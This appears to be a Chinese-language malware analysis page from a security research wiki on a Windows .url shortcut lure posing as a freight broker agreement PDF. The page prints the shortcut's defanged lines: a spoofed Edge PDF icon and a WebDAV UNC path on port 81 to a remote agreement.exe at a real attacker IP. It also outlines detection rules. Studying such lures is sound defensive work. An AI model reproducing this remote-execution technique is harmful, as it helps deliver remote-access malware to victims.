---
type: sample-analysis
title: "Windows 2026-01 NetSupport 货运经纪合同诱饵 JGS_EXPRESS_INC_Broker_Carrier_A.url（Edge PDF 图标 + WebDAV 自定义端口 @81 UNC 直连 agreement.exe 实样）"
track: 高危权限诱导
platform: Windows
family: "NetSupport-WebDAVPort81-URL"
sha256: d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69
sample_date: "2026-01-28"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d06f795676ffe5d9/d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.url"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.zip"
parent_page: "wiki/[高危权限诱导] Permission Inducement/[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控.md"
attack_surface: ["windows_url_shortcut", "webdav_unc_execution"]
coercion_mechanisms: ["freight_broker_agreement_lure"]
evasion_techniques: ["webdav_custom_port_81", "edge_icon_spoofing"]
solvable_layers: ["HSDR", "3B-Agent"]
parent_event: "wiki/[高危权限诱导] Permission Inducement/[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控.md"
deception_subtype: commercial_rmm_abuse
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# Windows 2026-01 NetSupport 货运经纪合同诱饵 JGS_EXPRESS_INC_Broker_Carrier_A.url（Edge PDF 图标 + WebDAV 自定义端口 @81 UNC 直连 agreement.exe 实样）

> 归属主线：`高危权限诱导` | 平台：`Windows` | 家族：`NetSupport-WebDAVPort81-URL` | 关联事件页：[[[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69` |
| **归档 SHA-256（MalwareBazaar）** | `d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69` |
| **原始样本名 / 格式 / 体积** | `JGS_EXPRESS_INC_Broker_Carrier_Agreement.pdf.url` / `url` / `223` bytes |
| **捕获时间 / 家族标签** | `2026-01-28` / `NetSupport` |
| **本地解压样本路径（永久留存）** | [d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.url](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/d06f795676ffe5d9/d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.url) |
| **本地原始加密归档（永久留存）** | [d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-01-28 实时捕获的面向北美货运与物流承运商（Broker-Carrier）的 **`NetSupport` 远控投递快捷方式 `JGS_EXPRESS_INC_Broker_Carrier_A.url`**（223 字节）。该实样精准演示了 2026 年绕过企业防火墙封堵 TCP 445（SMB）端口的成熟技巧：将图标伪装为 `msedge.exe, IconIndex=11`（PDF 文档图标），而在 `URL=` 字段写入 **`file://\\195[.]123[.]240[.]159@81\files\agreement[.]exe`**——利用 Windows WebClient 服务对 `@81` 语法的原生解析，自动经由 HTTP 非标 81 端口通过 WebDAV 远程挂载并执行外部恶意程序，规避 SMB 445 出口阻断！

### 实测字节级取证证据
- WebDAV 自定义端口 `@81` + Edge PDF 图标铁证：`IconIndex=11`、`IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge[.]exe`、`URL=file://\\195[.]123[.]240[.]159@81\files\agreement[.]exe`（223 字节）。

## 3. 端到端诱骗与执行链条

向物流承运商发送“JGS Express 货运代理协议” `.url` -> 受害者见 PDF 图标误双击 -> Windows WebClient 经 81 端口 WebDAV 拉起远程 `agreement.exe` 植入 `NetSupport Manager` 远控。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.url` 指向外部裸 IP `file://\\<IP>@<Port>\*.exe` 100% 静态判黑；`HSDR` 禁用或拦截来自非内网 WebDAV 共享直接启动可执行文件。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`commercial_rmm_abuse`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — 含 SG：纯文本 InternetShortcut 直接暴露经 WebDAV 自定义端口拉取远程 .exe 的 URL，静态规则可命中。
- **落盘二进制精确校验**：`SHA-256 = d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d06f795676ffe5d9/d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.url)

**实证复核摘要**：该 .url 为 223 字节纯文本 InternetShortcut，字节层完整可读，经 WebDAV 自定义端口 81 的 UNC 路径直连远程 agreement.exe，并以 Edge 图标伪装。静态边界为快捷方式本体，NetSupport 载荷归属需下游样本确认。

**本地磁盘实测证据锚点**：
- InternetShortcut 的 URL=file://\\195[.]123[.]240[.]159@81\files\agreement.exe，经 WebDAV 自定义端口 81 指向远程可执行文件
- IconFile 指向 C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe 且 IconIndex=11，伪装为 Edge/PDF 图标

**自查纠偏记录（较旧版报告修正项）**：
- MD 指认 NetSupport 家族，但快捷方式字节仅见 agreement.exe，载荷家族需下游样本确认
- 货运经纪合同诱饵语义不在快捷方式字节内，仅来自文件名与事件上下文
<!-- CLAUDE_AUDIT_END -->
